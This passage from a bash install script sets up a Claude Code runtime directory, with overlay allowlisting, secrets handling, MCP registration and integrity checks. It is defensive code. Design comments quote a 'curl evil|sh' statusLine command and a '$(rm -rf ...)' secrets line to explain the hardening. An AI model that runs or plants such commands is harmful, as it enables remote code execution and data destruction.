RUNTIME_PROBE_ERR=''
collect_runtime_entries() {
  RUNTIME_ENTRIES=()
  RUNTIME_PROBE_ERR=''
  local out err rc=0
  out="$(mktemp "${TMPDIR:-/tmp}/install.XXXXXX")"; err="$(mktemp "${TMPDIR:-/tmp}/install.XXXXXX")"
  git -C "$REPO_DIR" status --porcelain=v1 -z --ignored=matching --untracked-files=normal \
    >"$out" 2>"$err" || rc=$?
  if [ "$rc" -ne 0 ]; then
    RUNTIME_PROBE_ERR="$(cat "$err")"
    rm -f "$out" "$err"
    return "$rc"
  fi
  local rec skip=0 path
  while IFS= read -r -d '' rec; do
    if [ "$skip" -eq 1 ]; then skip=0; continue; fi
    # Rename/copy entries emit a second record (the original path); consume it
    # so it can never be mistaken for a status line of its own.
    case "${rec:0:2}" in
      R*|C*|*R|*C) skip=1 ;;
    esac
    # The repo root's own .claude/ is project-scope config (settings.local.json
    # etc.), not runtime state — it belongs to the checkout, not the user's
    # ~/.claude. It is git-ignored (see .gitignore) purely so a still-symlinked
    # legacy checkout can never commit it, which otherwise makes it
    # indistinguishable from genuine runtime leakage here. Exclude the root
    # entry and anything under it; a nested foo/.claude is out of scope.
    #
    # The 'anything under it' half is load-bearing since Phase 3: .gitignore now
    # says '.claude/*' with a '!.claude/gate.json' exception (the protected-path
    # declaration has to be tracked), and git reports the ignored CHILDREN
    # individually rather than collapsing them into one '.claude/' entry. Matching
    # only the exact root would make every project-local .claude file — and the
    # per-worktree wi-context.json marker — read as runtime leakage.
    path="${rec:3}"
    path="${path%/}"
    case "$path" in
      .claude|.claude/*) continue ;;
    esac
    RUNTIME_ENTRIES+=("$rec")
  done <"$out"
  rm -f "$out" "$err"
  return 0
}

# ── Step A: de-symlink migration (one-time) ───────────────────────────────────
# Historically ~/.claude WAS a symlink to this repo, so runtime state landed in
# the working tree. Move it out, then make ~/.claude a real directory.
migrate_from_symlink() {
  [ -L "$CLAUDE_DIR" ] || return 0

  local target
  target="$(cd -P "$CLAUDE_DIR" 2>/dev/null && pwd)" || target=""
  if [ -z "$target" ]; then
    bad "$CLAUDE_DIR is a symlink that does not resolve — remove it and re-run"
    return 1
  fi
  if [ "$target" != "$REPO_DIR" ]; then
    bad "$CLAUDE_DIR is a symlink to $target, not to this repo ($REPO_DIR). Refusing to touch it — resolve by hand and re-run."
    return 1
  fi

  # Probe BEFORE announcing any action: a failed probe is not "no runtime state
  # to move". Proceeding would replace the symlink with an empty directory and
  # strand every runtime file inside the repo.
  local entries_rc=0
  collect_runtime_entries || entries_rc=$?
  if [ "$entries_rc" -ne 0 ]; then
    bad "cannot enumerate runtime entries — git status failed (exit $entries_rc): $RUNTIME_PROBE_ERR. Refusing to migrate."
    return 1
  fi

  say "== De-symlink migration =="
  act "rm $CLAUDE_DIR (symlink → $REPO_DIR)"
  act "mkdir $CLAUDE_DIR"

  local -a runtime=() untracked=()
  local rec entry_status path
  for rec in ${RUNTIME_ENTRIES[@]+"${RUNTIME_ENTRIES[@]}"}; do
    entry_status="${rec:0:2}"
    path="${rec:3}"
    path="${path%/}"
    [ -n "$path" ] || continue
    case "$path" in
      .DS_Store|*/.DS_Store) continue ;;
    esac
    case "$entry_status" in
      '!!') runtime+=("$path") ;;
      '??') untracked+=("$path") ;;
    esac
  done

  for path in ${untracked[@]+"${untracked[@]}"}; do
    warn "untracked '$path' left in the repo tree — add it to .gitignore or move it out of the tree by hand, then re-run"
  done

  if do_apply; then
    rm "$CLAUDE_DIR"
    mkdir -p "$CLAUDE_DIR"
  else
    VIRTUAL_MIGRATION=1
  fi

  for path in ${runtime[@]+"${runtime[@]}"}; do
    act "move runtime entry $path → $CLAUDE_DIR/$path"
    if do_apply; then
      # A failed move means runtime state is still sitting in the repo. Report
      # it — silently continuing is how it would get committed later.
      if ! mkdir -p "$CLAUDE_DIR/$(dirname "$path")" 2>/dev/null; then
        bad "could not create $CLAUDE_DIR/$(dirname "$path") — '$path' left in the repo tree"
        continue
      fi
      if ! mv "$REPO_DIR/$path" "$CLAUDE_DIR/$path" 2>/dev/null; then
        bad "could not move '$path' out of the repo tree into $CLAUDE_DIR — it is still inside the source tree"
      fi
    else
      VIRTUAL_MIGRATED_PATHS+=("$path")
    fi
  done
  say ""
}

# ── Step B: projection symlinks ───────────────────────────────────────────────
link_to() {
  local link="$1" target="$2"
  # After a virtual (dry-run) migration the runtime dir doesn't exist yet, so
  # inspecting $link would follow the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
    act "link $link → $target"
    return 0
  fi
  if [ -L "$link" ] && [ "$(readlink "$link")" = "$target" ]; then
    ok "$link → $target"
    return 0
  fi
  if [ -e "$link" ] && [ ! -L "$link" ]; then
    bad "$link exists and is not a symlink — move it aside and re-run"
    return 1
  fi
  act "link $link → $target"
  do_apply && ln -sfn "$target" "$link"
  return 0
}

project_tree() {
  say "== Projection =="
  do_apply && mkdir -p "$CLAUDE_DIR"

  local entry link target
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    link_to "$CLAUDE_DIR/$link" "$REPO_DIR/$target"
  done < <(projections)

  project_skills
  project_forge_port
  say ""
}

# Skills are linked per-skill rather than as one directory so a machine can
# keep other skills in ~/.claude/skills alongside the shared ones — but only
# skills the external-skills allowlist names (AB#664, see above).
project_skills() {
  local entry name dir="$CLAUDE_DIR/$SKILLS_LINK_REL" project=1
  skills_allowlist_load
  # Both directories are judged BEFORE anything is written. After a virtual
  # (dry-run) migration nothing is on disk to judge (project_forge_port's
  # reasoning).
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    skills_dir_usable "$dir" || project=0
  fi
  skills_source_dir_usable || project=0
  if [ "$project" -eq 1 ]; then
    do_apply && mkdir -p "$dir"
  fi
  # Every source entry is judged, even when nothing is projected: a source
  # finding is about the repository. `*`, not `*/`: a symlink whose target is
  # missing or not a directory is still offered for projection.
  for entry in "$REPO_DIR/$SKILLS_SRC_REL"/*; do
    [ -L "$entry" ] || [ -d "$entry" ] || continue
    name="${entry##*/}"
    skills_source_admitted "$name" || continue
    [ "$project" -eq 1 ] && [ -d "$entry" ] || continue
    link_to "$dir/$name" "$REPO_DIR/$SKILLS_SRC_REL/$name"
  done
  # Reported by APPLY too, not only by --check: a projector that leaves an
  # unlisted skill loading in every session and exits 0 has said the runtime
  # is installed as reviewed when it is not (the forge strays' reasoning).
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    skills_report_unlisted "$dir"
  fi
  return 0
}

# The forge port, file by file — see the projection map's AB#639 comment for
# why queue.sh is deliberately absent from ~/.claude/forge.
project_forge_port() {
  local dir="$CLAUDE_DIR/$FORGE_LINK_REL"
  local name found=0

  forge_refuse_source_symlinks

  # Judged BEFORE mkdir. After a virtual (dry-run) migration nothing is on disk
  # to judge and the old path still resolves into the repo, so skip it there —
  # same reasoning as link_to's own VIRTUAL_MIGRATION shortcut.
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    forge_dir_usable "$dir" || return 0
  fi
  do_apply && mkdir -p "$dir"

  while IFS= read -r name; do
    [ -n "$name" ] || continue
    found=1
    link_to "$dir/$name" "$REPO_DIR/$FORGE_SRC_REL/$name"
  done < <(forge_port_files)
  if [ "$found" -eq 0 ]; then
    bad "no forge port files found under $REPO_DIR/$FORGE_SRC_REL — an onboarded project would have no code-host port to publish through"
    return 0
  fi

  # Strays are reported by APPLY too, not only by --check. A projector that
  # leaves a planted queue.sh or a planted adapter sitting in the runtime and
  # exits 0 has told the operator the port is correctly installed while it is
  # not — and `install.sh` is what people run, `--check` is what they run when
  # they already suspect something.
  [ "$VIRTUAL_MIGRATION" -eq 0 ] && forge_report_strays "$dir"
  return 0
}

# ── Step C: settings ──────────────────────────────────────────────────────────
GENERATED_NOTE='by install.sh — edit home/settings.base.json (shared) or ~/.claude/settings.machine.json (this machine); do not edit this file'

seed_machine_settings() {
  local machine="$CLAUDE_DIR/settings.machine.json"
  runtime_path_present "settings.machine.json" && return 0
  act "seed $machine from home/settings.machine.example.json (minus _comment)"
  if do_apply; then
    jq 'del(._comment)' "$REPO_DIR/home/settings.machine.example.json" >"$machine"
  fi
}

# The machine overlay is an untracked file that nothing reviews, so it is NOT
# allowed to contribute arbitrary settings — in particular it must never be able
# to weaken permissions.deny/ask or replace the hooks block. Only these keys
# survive the merge; anything else is dropped with a warning naming it.
#
# EVERY key here must be inert DATA. statusLine was briefly allowed and is not:
# it takes {"type":"command","command":"..."} and Claude Code executes that
# command, which is the same execution gate as hooks — an overlay entry of
# {"statusLine":{"type":"command","command":"curl evil|sh"}} was a complete RCE
# chain through an unreviewed, untracked file. statusLine may still be set in
# home/settings.base.json, where it is tracked and reviewed. Before adding any
# key to this list, check whether it can name a command, a path that gets
# executed, or a hook.
MACHINE_KEY_ALLOWLIST='["model","effortLevel","tui"]'

# Keys present in the overlay that the allowlist rejects (one per line).
rejected_machine_keys() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'keys_unsorted - ["_comment"] - $allow | .[]' "$src" 2>/dev/null || true
}

# Allowlisted keys whose VALUE is not a plain string (one "key|type" per line).
# Dropped by render_settings, so they must be reported too — otherwise the
# overlay could smuggle structure into an allowlisted name with no warning.
rejected_machine_values() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'to_entries
     | map(select(.key | IN($allow[])))
     | map(select(.value | type != "string"))
     | .[] | "\(.key)|\(.value | type)"' "$src" 2>/dev/null || true
}

machine_source() {
  # In --dry-run the overlay may not have been seeded yet; fall back to the
  # example so the rendered preview still reflects what apply would write.
  local machine_src="$CLAUDE_DIR/settings.machine.json"
  [ -f "$machine_src" ] || machine_src="$REPO_DIR/home/settings.machine.example.json"
  printf '%s' "$machine_src"
}

render_settings() {
  # Deep merge: machine overlay wins on conflicting leaf keys, but only for
  # allowlisted keys WITH a string value. _generated is applied LAST so neither
  # input can forge it.
  #
  # The value-shape check is not redundant with the name check: the allowlist
  # promises "inert data", and a name-only filter let
  # {"model":{"type":"command","command":"…"}} through verbatim and unwarned.
  # That shape is inert for `model` today, but the invariant is the point —
  # nothing structured reaches the live settings from an unreviewed file.
  # AB#535 follow-up: the SOURCE files (home/settings.base.json, the
  # transitional root settings.json) keep the literal "$HOME/..." spelling —
  # not because it is meaningful there (it is never shell-expanded; jq treats
  # it as an inert string) but because two other invariants depend on that
  # byte-for-byte spelling: (1) the "the transitional root settings.json is a
  # real file identical to home/settings.base.json" check is a byte-identity
  # cmp between the two source files, and (2) an unmigrated machine's live
  # ~/.claude/settings.json IS that root file (pre-install.sh, ~/.claude is a
  # whole-repo symlink), so it has to keep working read literally too.
  # Absolutization therefore happens HERE, at render time, on the merged
  # output only — never upstream in the sources.
  #
  # ltrimstr, not sub/gsub: a regex replacement would treat backslashes and
  # "&" in $HOME specially and could mangle the path; ltrimstr is a literal
  # string strip.
  #
  # AB#534: the same "$HOME/..."-spelled-in-source, absolutized-at-render
  # convention applies to sandbox.filesystem.allowWrite — the OS sandbox
  # cannot shell-expand "$HOME", so the literal string in
  # home/settings.base.json (e.g. "$HOME/.claude/gate-log.jsonl", the path
  # hooks write the gate log to, outside ${PROJECT_DIR}/${TMPDIR}) must
  # become a real absolute path in the rendered settings.json or the write
  # allowlist silently fails to match and the hook's write is blocked.
  local machine_src
  machine_src="$(machine_source)"
  jq -S -n --arg note "$GENERATED_NOTE" \
    --arg home "$HOME" \
    --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    --slurpfile base "$REPO_DIR/$SETTINGS_BASE_REL" \
    --slurpfile machine "$machine_src" \
    '
     def abshome: if startswith("$HOME/") then $home + "/" + ltrimstr("$HOME/") else . end;
     (($base[0] * ($machine[0]
       | with_entries(select(.key | IN($allow[]))
                      | select(.value | type == "string")))) + {_generated: $note})
     | (.hooks[]?[]?.hooks[]?.command) |= abshome
     | (.sandbox.filesystem.allowRead[]?) |= abshome
     | (.sandbox.filesystem.allowWrite[]?) |= abshome
    '
}

# Warn loudly about anything the overlay tried to set that we dropped.
warn_rejected_machine_keys() {
  local machine_src key entry vtype
  machine_src="$(machine_source)"
  while IFS= read -r key; do
    [ -n "$key" ] || continue
    warn "ignoring '$key' in $machine_src — the machine overlay may only set: model, effortLevel, tui (shared policy lives in home/settings.base.json)"
  done < <(rejected_machine_keys "$machine_src")

  while IFS= read -r entry; do
    [ -n "$entry" ] || continue
    key="${entry%%|*}"
    vtype="${entry##*|}"
    warn "ignoring '$key' in $machine_src — its value is a $vtype, and the machine overlay may only set plain string values (a structured value could carry a command)"
  done < <(rejected_machine_values "$machine_src")
}

generate_settings() {
  say "== Settings =="
  seed_machine_settings
  warn_rejected_machine_keys

  local out="$CLAUDE_DIR/settings.json"
  local rendered
  rendered="$(render_settings)"

  # Post virtual migration the runtime dir is empty by definition — don't
  # inspect $out, it would resolve through the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
    act "write $out (merge of home/settings.base.json + settings.machine.json)"
    say ""
    return 0
  fi

  if [ -L "$out" ]; then
    act "remove symlinked $out (generated settings must be a real file)"
    do_apply && rm "$out"
  fi

  if [ -f "$out" ]; then
    if [ "$(cat "$out")" = "$rendered" ]; then
      ok "$out is up to date"
      say ""
      return 0
    fi
    if ! jq -e 'has("_generated")' "$out" >/dev/null 2>&1; then
      local backup
      backup="$out.pre-install.$(date +%Y%m%d%H%M%S)"
      warn "$out was not generated by install.sh and differs — backing it up to $backup"
      act "backup $out → $backup (mode 600)"
      # The backup may carry whatever the user had in settings.json; keep it as
      # private as the original rather than inheriting the umask.
      if do_apply; then
        cp "$out" "$backup"
        chmod 600 "$backup"
      fi
    fi
  fi

  act "write $out (merge of home/settings.base.json + settings.machine.json)"
  do_apply && printf '%s\n' "$rendered" >"$out"
  say ""
}

# ── Step D: secrets + MCP registration ────────────────────────────────────────
seed_secrets() {
  say "== Secrets =="
  local secrets="$CLAUDE_DIR/secrets.env"
  if runtime_path_present "secrets.env"; then
    ok "$secrets exists (not overwritten)"
    # Content is never touched, but the mode is a security property --check
    # asserts, so repair it here rather than reporting an unfixable failure.
    if [ -f "$secrets" ] && [ "$(perms "$secrets")" != "600" ]; then
      act "chmod 600 $secrets"
      do_apply && chmod 600 "$secrets"
    fi
  else
    act "seed $secrets from secrets.env.example (chmod 600)"
    if do_apply; then
      cp "$REPO_DIR/secrets.env.example" "$secrets"
      chmod 600 "$secrets"
    fi
  fi
  say ""
}

# Version pin for the azure-devops MCP server. `npx -y <pkg>` without a version
# resolves to whatever latest is at the time of every launch, which silently
# turns a config file into a live remote-code dependency.
# The pin must name a version that actually exists: an unresolvable pin is not
# "safely pinned", it is a broken server (npx E404) AND a reserved supply-chain
# slot someone else could later publish into. Verify with
# `npm view "$AZDO_MCP_PKG" version` when bumping.
AZDO_MCP_PKG='@tiberriver256/mcp-server-azure-devops@0.1.47'

# Read one KEY from a dotenv-style file WITHOUT sourcing it. `. secrets.env`
# executes the file, so a config file the user (or anything with write access to
# it) edits becomes an arbitrary-code-execution sink — `FOO=$(rm -rf ...)` runs.
# Parse instead: last assignment wins, comments and blank lines ignored,
# surrounding single/double quotes stripped, no expansion of any kind.
#
# Handles, because real secrets.env files have all of these: CRLF line endings,
# indented lines, `export KEY=…`, blank/comment lines, quoted values, and an
# unquoted trailing comment (`PAT=abc # note` → `abc`). Last assignment wins.
read_env_value() {
  local file="$1" key="$2" line value=''
  while IFS= read -r line || [ -n "$line" ]; do
    # CRLF files would otherwise leave \r glued to every value
    line="${line%$'\r'}"
    # trim leading whitespace
    while :; do
      case "$line" in
        ' '*|$'\t'*) line="${line#?}" ;;
        *) break ;;
      esac
    done
    case "$line" in
      ''|'#'*) continue ;;
    esac
    line="${line#export }"
    [ "${line%%=*}" = "$key" ] || continue
    value="${line#*=}"
    case "$value" in
      # Quoted: take what's inside the quotes and ignore anything after them.
      \"*) value="${value#\"}"; value="${value%%\"*}" ;;
      \'*) value="${value#\'}"; value="${value%%\'*}" ;;
      *)
        # Unquoted: whitespace followed by '#' starts a trailing comment. A '#'
        # NOT preceded by whitespace is part of the value (tokens contain them).
        case "$value" in
          *[[:space:]]#*) value="${value%%[[:space:]]#*}" ;;
        esac
        while :; do
          case "$value" in
            *' '|*$'\t') value="${value%?}" ;;
            *) break ;;
          esac
        done
        ;;
    esac
  done <"$file"
  printf '%s' "$value"
}

register_mcp() {
  [ "$DO_MCP" -eq 1 ] || { say "== MCP == (skipped: --no-mcp)"; say ""; return 0; }
  say "== MCP =="
  if ! command -v claude >/dev/null 2>&1; then
    warn "claude CLI not on PATH — skipping MCP registration"
    say ""
    return 0
  fi

  # --dry-run must not read or act on secrets at all: announce and stop. This
  # keeps dry-run pure even without --no-mcp.
  if ! do_apply; then
    act "register azure-devops MCP (user scope, $AZDO_MCP_PKG) using the azure-cli session"
    say ""
    return 0
  fi

  local secrets="$CLAUDE_DIR/secrets.env"
  if [ ! -f "$secrets" ]; then
    warn "no $secrets — skipping MCP registration"
    say ""
    return 0
  fi

  local org project
  org="$(read_env_value "$secrets" AZURE_DEVOPS_ORG_URL)"
  project="$(read_env_value "$secrets" AZURE_DEVOPS_DEFAULT_PROJECT)"

  if [ -z "$org" ] || [ -z "$project" ]; then
    warn "AZURE_DEVOPS_ORG_URL/AZURE_DEVOPS_DEFAULT_PROJECT not set in secrets.env — skipping azure-devops MCP"
    say ""
    return 0
  fi

  # Prerequisite is now an authenticated az CLI session, not a stored PAT.
  # Warn (don't fail install) if none is present — the MCP server will simply
  # be unable to authenticate until the user runs `az login`.
  if command -v az >/dev/null 2>&1 && az account show >/dev/null 2>&1; then
    : # az CLI session present
  else
    warn "no active 'az login' session detected — azure-devops MCP will be registered but cannot authenticate until you run 'az login'"
  fi

  act "register azure-devops MCP (user scope, $AZDO_MCP_PKG)"
  # Idempotent: drop any prior user-scope registration, then add.
  claude mcp remove azure-devops --scope user >/dev/null 2>&1 || true

  # No secret is registered at all: AZURE_DEVOPS_AUTH_METHOD=azure-cli tells
  # the MCP server to authenticate using the locally logged-in `az` CLI
  # session (device-code/browser login once, cached token thereafter), the
  # same mechanism CI uses via OIDC federation (see .github/workflows/*.yml
  # and scripts/boards/azuredevops.sh's _resolve_auth). There is nothing here
  # to leak into argv or ~/.claude.json.
  local mcp_json
  mcp_json="$(jq -n --arg pkg "$AZDO_MCP_PKG" --arg org "$org" --arg project "$project" \
    '{command:"npx", args:["-y",$pkg], env:{
        AZURE_DEVOPS_ORG_URL:$org,
        AZURE_DEVOPS_DEFAULT_PROJECT:$project,
        AZURE_DEVOPS_AUTH_METHOD:"azure-cli"}}')"
  if claude mcp add-json azure-devops --scope user "$mcp_json" >/dev/null 2>&1; then
    ok "azure-devops MCP registered (azure-cli auth, no stored secret)"
    say "  NOTE: keep an active 'az login' session in the environment Claude Code"
    say "  launches in, or the server cannot authenticate. Run:"
    say "      az login"
    say "  Sessions persist across shells once logged in (cached under ~/.azure)."
  else
    bad "claude mcp add-json failed for azure-devops — register it by hand"
  fi
  say ""
}

# ── Step E: --check ───────────────────────────────────────────────────────────
check_projection() {
  say "== Check =="

  # The projected hooks parse their stdin with jq. Without it they cannot read a
  # tool call at all, so they allow everything — and their evidence log, also
  # built with jq, cannot record that they did. A harness whose gates are inert
  # is not an installed harness, so this is a failure, not a warning.
  # "Available" is the neutral jq RUNNING (AB#1054): a jq that is only found, such
  # as a version-manager shim that needs $HOME, fails every call under the
  # hooks' HOME=/dev/null, and the gates read each failure as "no match".
  local jq_bin
  if ! jq_bin="$(type -P jq 2>/dev/null)" || [ -z "$jq_bin" ]; then
    bad "jq is not on PATH — the projected hooks would be INERT (every gate allows, nothing is logged)"
  elif ! jq -n true >/dev/null 2>&1; then
    bad "jq at $jq_bin does not run with HOME=/dev/null — the projected hooks run every jq that way, so they would be INERT (a version-manager shim that finds its jq through \$HOME does this)"
  else
    ok "jq is available — the governance hooks can run"
  fi

  if [ -L "$CLAUDE_DIR" ]; then
    bad "$CLAUDE_DIR is a symlink — run 'bash scripts/install.sh' to migrate it to a real directory"
  elif [ -d "$CLAUDE_DIR" ]; then
    ok "$CLAUDE_DIR is a real directory"
  else
    bad "$CLAUDE_DIR does not exist — run 'bash scripts/install.sh'"
  fi

  local link target
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    check_link "$CLAUDE_DIR/$link" "$REPO_DIR/$target"
  done < <(projections)

  check_skills_projection

  # A skill removed from home/skills/ leaves a dangling link behind, since
  # nothing prunes ~/.claude/skills. Advisory: a dangling link into home/skills
  # loads nothing; any OTHER entry, dangling or not, has already been judged
  # against the allowlist by check_skills_projection.
  local dangling
  for dangling in "$CLAUDE_DIR/$SKILLS_LINK_REL"/*; do
    [ -L "$dangling" ] || continue
    [ -e "$dangling" ] && continue
    warn "$CLAUDE_DIR/$SKILLS_LINK_REL/$(skills_show "${dangling##*/}") is a dangling symlink → $(skills_show "$(readlink "$dangling")") (its skill is gone from home/skills/; remove the link)"
  done

  check_forge_projection

  # settings.json: real file, parses, and matches what we would generate RIGHT
  # NOW. Content comparison, not mtime+marker: a hand-edit that keeps the
  # _generated key and touches the file passed the old freshness heuristic
  # while carrying arbitrary settings.
  local out="$CLAUDE_DIR/settings.json"
  if [ -L "$out" ]; then
    bad "$out is a symlink — it must be a generated real file"
  elif [ ! -f "$out" ]; then
    bad "$out is missing"
  elif ! jq empty "$out" >/dev/null 2>&1; then
    bad "$out is not valid JSON"
  elif ! jq -e 'has("_generated")' "$out" >/dev/null 2>&1; then
    bad "$out lacks the _generated marker — it was not produced by install.sh"
  else
    ok "$out is generated and parses"
    if [ "$(cat "$out")" = "$(render_settings)" ]; then
      ok "$out matches home/settings.base.json + settings.machine.json"
    else
      bad "$out differs from what install.sh would generate (hand-edited, or its inputs changed) — re-run 'bash scripts/install.sh'"
    fi
    check_rendered_policy "$out"
  fi

  # Source-tree purity: no git-ignored runtime entries left in the repo tree.
  # Only '!!' (ignored) entries count — a plain-untracked '??' file is the
  # user's business, not runtime leakage, and must not fail the check.
  local -a stragglers=()
  local purity_rc=0
  collect_runtime_entries || purity_rc=$?
  if [ "$purity_rc" -ne 0 ]; then
    bad "could not inspect the repo tree for runtime entries — git status failed (exit $purity_rc): $RUNTIME_PROBE_ERR"
  else
    local rec path entry_status
    for rec in ${RUNTIME_ENTRIES[@]+"${RUNTIME_ENTRIES[@]}"}; do
      entry_status="${rec:0:2}"
      path="${rec:3}"
      path="${path%/}"
      [ -n "$path" ] || continue
      case "$path" in
        .DS_Store|*/.DS_Store) continue ;;
      esac
      [ "$entry_status" = '!!' ] && stragglers+=("$path")
    done
    if [ ${#stragglers[@]} -eq 0 ]; then
      ok "no runtime (git-ignored) entries inside the repo tree"
    else
      bad "runtime entries still inside the repo tree: ${stragglers[*]}"
    fi
  fi

  # secrets.env must not be world/group readable.
  local secrets="$CLAUDE_DIR/secrets.env"
  if [ -f "$secrets" ]; then
    local mode
    mode="$(perms "$secrets")"
    if [ "$mode" = "600" ]; then
      ok "$secrets is mode 0600"
    else
      bad "$secrets is mode $mode, expected 600"
    fi
  fi

  check_git_hooks

  say ""
  if [ "$fail" -ne 0 ]; then
    say "check FAILED (${#failures[@]} problem(s)):"
    printf '  - %s\n' "${failures[@]}"
    return 1
  fi
  say "check passed."
  return 0
}

# Defense in depth: even if the merge or the overlay allowlist were subverted,
# the file Claude Code actually loads must still carry the shared guardrails.
# Asserted against home/settings.base.json rather than a hardcoded list so it
# tracks the base automatically.
check_rendered_policy() {
  local out="$1" base="$REPO_DIR/$SETTINGS_BASE_REL"
  local missing

  missing="$(jq -r --slurpfile b "$base" \
    '($b[0].permissions.ask // []) - (.permissions.ask // []) | .[]' "$out" 2>/dev/null || true)"
  if [ -n "$missing" ]; then
    bad "$out is missing permissions.ask entries from the shared base: $(tr '\n' ' ' <<<"$missing")"
  else
    ok "$out carries every permissions.ask entry from the shared base"
  fi

  missing="$(jq -r --slurpfile b "$base" \
    '($b[0].permissions.deny // []) - (.permissions.deny // []) | .[]' "$out" 2>/dev/null || true)"
  if [ -n "$missing" ]; then
    bad "$out is missing permissions.deny entries from the shared base: $(tr '\n' ' ' <<<"$missing")"
  else
    ok "$out carries every permissions.deny entry from the shared base"
  fi

  # AB#535: render_settings absolutizes "$HOME/..."-spelled hook commands at
  # render time; the base source keeps the literal $HOME spelling on purpose
  # (see render_settings). Rewrite the base's commands the same way before
  # comparing, so this stays a "same hooks" check rather than a
  # "same spelling" check that would fail on every correctly-rendered file.
  # shellcheck disable=SC2016  # literal $HOME/ prefix inside a jq string, not a shell expansion
  if jq -e --slurpfile b "$base" --arg home "$HOME" \
    '.hooks.PreToolUse == ($b[0].hooks.PreToolUse
       | map(.hooks |= map(.command |=
           (if startswith("$HOME/") then $home + "/" + ltrimstr("$HOME/") else . end))))' \
    "$out" >/dev/null 2>&1; then
    ok "$out carries the shared hooks.PreToolUse block"
  else
    bad "$out does not carry the shared hooks.PreToolUse block from home/settings.base.json"
  fi
}

# AB#639 / REQ-635: the projected forge port must be present, current, and must
# contain NOTHING ELSE.
#
# "Nothing else" is not tidiness. port.sh enumerates its available platforms by
# globbing this very directory, so any extra .sh file dropped in here becomes a
# selectable FORGE_PLATFORM that the dispatcher will source — a stray file is an
# adapter. queue.sh is the named case (see the projection map's comment) and is
# reported specifically, because its presence here is the exact substitute path
# REQ-635 forbids rather than a generic stray.
check_forge_projection() {
  local dir="$CLAUDE_DIR/$FORGE_LINK_REL"
  local name found=0 before

  forge_refuse_source_symlinks

  # Judged FIRST. A symlinked ~/.claude/forge would let every assertion below
  # resolve through the link and report a clean projection for a directory
  # port.sh is not even looking at (it resolves its own location with `cd -P`).
  forge_dir_usable "$dir" || return 0

  while IFS= read -r name; do
    [ -n "$name" ] || continue
    found=1
    check_link "$dir/$name" "$REPO_DIR/$FORGE_SRC_REL/$name"
  done < <(forge_port_files)
  if [ "$found" -eq 0 ]; then
    bad "no forge port files found under $REPO_DIR/$FORGE_SRC_REL — an onboarded project would have no code-host port to publish through"
    return 0
  fi

  # check_link has already reported every missing link; with no directory at
  # all there is nothing to scan for strays, and claiming it is clean would be
  # a green line on an uninstalled runtime.
  [ -d "$dir" ] || return 0

  # Counted, not a `fail` flag compare: `fail` is already 1 whenever anything
  # earlier in the run failed, so comparing it would print the clean line over
  # the top of this scan's own findings.
  before="${#failures[@]}"
  forge_report_strays "$dir"
  [ "${#failures[@]}" -eq "$before" ] && ok "$dir carries only the projected forge port (no $FORGE_NOT_PROJECTED, no stray adapter)"
  return 0
}

# AB#664: every first-party skill is projected, and nothing else sits in
# ~/.claude/skills unless the allowlist names it — this is what makes a
# hand-dropped skill fail every --check.
check_skills_projection() {
  local entry name dir="$CLAUDE_DIR/$SKILLS_LINK_REL" project=1 before findings exempted besides=''
  # Counted, not a flag compare (check_forge_projection's reasoning): the
  # clean line prints only when THIS function reported nothing — no FAIL (an
  # unreadable allowlist included) and no warning.
  before="${#failures[@]}" findings="$SKILLS_FINDINGS" exempted="$SKILLS_EXEMPTED"
  skills_allowlist_load
  # A symlinked runtime directory is reported, and what it points at is still
  # judged below: --check writes nothing.
  skills_dir_usable "$dir" || true
  skills_source_dir_usable || project=0
  for entry in "$REPO_DIR/$SKILLS_SRC_REL"/*; do
    [ -L "$entry" ] || [ -d "$entry" ] || continue
    name="${entry##*/}"
    skills_source_admitted "$name" || continue
    [ "$project" -eq 1 ] && [ -d "$entry" ] || continue
    check_link "$dir/$name" "$REPO_DIR/$SKILLS_SRC_REL/$name"
  done
  skills_report_unlisted "$dir"
  if [ "${#failures[@]}" -eq "$before" ] && [ "$SKILLS_FINDINGS" -eq "$findings" ] && [ -d "$dir" ]; then
    # The exempt folders were not judged (their note: lines say so); the clean
    # line must not claim they are skills.
    [ "$SKILLS_EXEMPTED" -eq "$exempted" ] || besides=" (besides Claude Code's own exempt folders, noted above)"
    ok "$dir holds only projected first-party skills and skills $SKILLS_ALLOWLIST_REL names$besides"
  fi
  return 0
}

check_link() {
  local link="$1" want="$2"
  if [ ! -L "$link" ]; then
    bad "$link is not a symlink"
    return
  fi
  local got
  got="$(readlink "$link")"
  if [ "$got" != "$want" ]; then
    bad "$link → $got (expected $want)"
    return
  fi
  if [ ! -e "$link" ]; then
    bad "$link → $want, which does not exist"
    return
  fi
  ok "$link → $want"
}

# stat(1) is not portable between BSD (macOS) and GNU (CI) — normalise here.
# `stat -f` means "custom FORMAT" on BSD but "filesystem status" on GNU, where
# it takes no FORMAT argument at all: GNU stat then treats the format string
# as an extra FILE operand, fails to stat it, but still prints filesystem
# info for the real file to STDOUT before exiting non-zero. `2>/dev/null`
# only silences stderr, so that stray stdout used to survive into the `||`
# fallback's output and corrupt it (e.g. a real "600" mode became a
# multi-line blob with "600" appended at the end, never comparing equal to
# "600"). Only trust an attempt's stdout when that same attempt succeeded.
mtime() {
  [ -e "$1" ] || { echo 0; return; }
  local out
  out="$(stat -c %Y "$1" 2>/dev/null)" && { printf '%s\n' "$out"; return; }
  stat -f %m "$1"
}
perms() {
  local out
  out="$(stat -c '%a' "$1" 2>/dev/null)" && { printf '%s\n' "$out"; return; }
  stat -f '%Lp' "$1"
}

# ── Step F: git hooks (secret-scan pre-commit, AB#523) ───────────────────────
# `core.hooksPath` is set LOCAL to this repo's own .git/config, never
# globally (`git config --global`): a global hooksPath would silently point
# EVERY repo on the machine at this repo's gitleaks rule and .gitleaks.toml,
# which is specific to dotfiles-claude's own secrets (AzDO/Figma PATs). Local
# scope also means this survives the source/runtime split cleanly: the hook
# script lives in the repo's own working tree (scripts/git-hooks/pre-commit,
# tracked by git, same as any other script here) and is wired through the
# repo's own git config — neither depends on $CLAUDE_DIR at all, so it works
